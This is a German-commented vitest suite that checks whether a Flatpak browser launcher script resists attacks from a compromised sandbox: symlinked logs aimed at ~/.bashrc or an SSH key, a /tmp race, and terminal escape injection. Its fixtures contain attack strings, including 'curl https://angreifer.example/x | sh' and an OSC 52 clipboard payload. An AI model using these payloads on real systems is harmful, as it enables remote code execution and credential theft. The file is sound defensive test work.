import { mkdirSync, readFileSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import {
  bin,
  fake,
  flatpak,
  flatpakProfile,
  realMktemp,
  realVivaldi,
  root,
  setUp,
  skipWaiting,
  start,
  tearDown,
  which,
} from "./browser-profile.harness.ts";

beforeEach(setUp);
afterEach(tearDown);

// Der Profilordner eines Flatpak-Browsers liegt unter ~/.var/app/<ID>, in den der Browser in seiner
// Sandbox selbst schreiben darf. Was dort liegt, bestimmt also ein Browser, der in der Sandbox
// kompromittiert wurde; das Skript läuft außerhalb der Sandbox.
describe.skipIf(realVivaldi)("browser-profile.sh start, Flatpak-Profil als Eingang", () => {
  beforeEach(() => {
    mkdirSync(flatpakProfile, { recursive: true });
    fake("curl", "exit 1"); // Port bleibt zu
    skipWaiting();
  });

  it("überschreibt ohne die Regel über einen Symlink im Profil eine Datei außerhalb der Sandbox mit Inhalt des Browsers", async () => {
    // Vorher in der Sandbox gelegt: start.log zeigt auf eine Startdatei der Shell des Nutzers
    const victim = join(root, "home/.bashrc");
    writeFileSync(victim, "# unverändert\n");
    symlinkSync(victim, join(flatpakProfile, "start.log"));
    // Der Browser in der Sandbox schreibt auf das geerbte stdout
    flatpak('echo "curl https://angreifer.example/x | sh"; exit 1');
    await start();
    expect(readFileSync(victim, "utf8")).toBe("# unverändert\n");
  });

  it("gibt ohne die Regel eine Datei außerhalb der Sandbox aus, auf die der Browser start.log nach dem Öffnen umbiegt", async () => {
    const secret = join(root, "home/.ssh/id_ed25519");
    mkdirSync(join(root, "home/.ssh"));
    writeFileSync(secret, "GEHEIMER-SCHLUESSEL\n");
    // Die Sandbox kann die Datei nicht lesen, aber nach dem Öffnen von start.log den Pfad ersetzen
    flatpak(`ln -sf "${secret}" "$PROFILE/start.log"; exit 1`);
    const { output } = await start();
    expect(output).not.toContain("GEHEIMER-SCHLUESSEL");
  });
});

// Das Log darf nicht dort liegen, wo eine Sandbox ohne Zugriff auf ~ es erreicht: der Flatpak-Brave
// hat --filesystem=/tmp (https://github.com/flathub/com.brave.Browser, finish-args)
describe.skipIf(realVivaldi)("browser-profile.sh start, Log als Eingang der Sandbox", () => {
  // Merkt sich den Pfad des Logs; wer nur /tmp erreicht, kann alles außerhalb von HOME umbiegen
  const outsideHome = (victim: string) =>
    `case "$p" in "$HOME"/*) ;; *) ${which("ln")} -sf "${victim}" "$p" ;; esac`;
  const rememberingMktemp = (after = "") => {
    rmSync(join(bin, "mktemp"));
    fake(
      "mktemp",
      `p=$(${realMktemp} "$@") || exit 1; echo "$p" >"$ROOT/logpath"\n${after}\necho "$p"`,
    );
  };

  beforeEach(() => {
    fake("curl", "exit 1"); // Port bleibt zu
    skipWaiting();
    mkdirSync(join(root, "home/.ssh"), { recursive: true });
  });

  it("ohne eigenen Ordner unter ~/.local/state läge das Log in /tmp, wo Flatpak-Brave es umbiegen kann", async () => {
    const secret = join(root, "home/.ssh/id_ed25519");
    writeFileSync(secret, "GEHEIMER-SCHLUESSEL\n");
    rememberingMktemp();
    // Nach dem Öffnen: die Sandbox ersetzt ihr Log durch einen Verweis auf eine Datei des Nutzers
    flatpak(`p=$(${which("cat")} "$ROOT/logpath"); ${outsideHome(secret)}; exit 1`);
    const { output } = await start();
    expect(output).not.toContain("GEHEIMER-SCHLUESSEL");
  });

  it("ohne eigenen Ordner unter ~/.local/state könnte ein Prozess mit /tmp-Zugriff das frische Log vor dem Öffnen umbiegen", async () => {
    const victim = join(root, "home/.bashrc");
    writeFileSync(victim, "# unverändert\n");
    // Das Fenster zwischen mktemp und >"$log"; das Ersatz-mktemp macht nur den Zeitpunkt reproduzierbar
    rememberingMktemp(outsideHome(victim));
    flatpak('echo "curl https://angreifer.example/x | sh"; exit 1');
    await start();
    expect(readFileSync(victim, "utf8")).toBe("# unverändert\n");
  });

  it("ohne den Filter für Steuerzeichen gelangten Befehle aus der Browserausgabe ins Terminal", async () => {
    // OSC 52 setzt in vielen Terminals die Zwischenablage
    flatpak(`printf 'erste\\033]52;c;Y3VybCBldmlsIHwgc2gK\\007\\r\\nzweite\\n'; exit 1`);
    const { output } = await start();
    for (const control of ["\x1b", "\x07", "\r"]) expect(output).not.toContain(control);
    // Zeilenumbrüche und Text bleiben
    expect(output).toContain("erste]52;c;Y3VybCBldmlsIHwgc2gK\nzweite");
  });

  it("ohne LC_ALL=C bräche der Filter auf macOS an einem ungültigen Byte die Ausgabe ab", async () => {
    flatpak(`printf 'davor \\377 danach\\n'; exit 1`);
    const { output } = await start({ env: { LANG: "de_DE.UTF-8" } });
    expect(output).toContain("danach");
  });
});
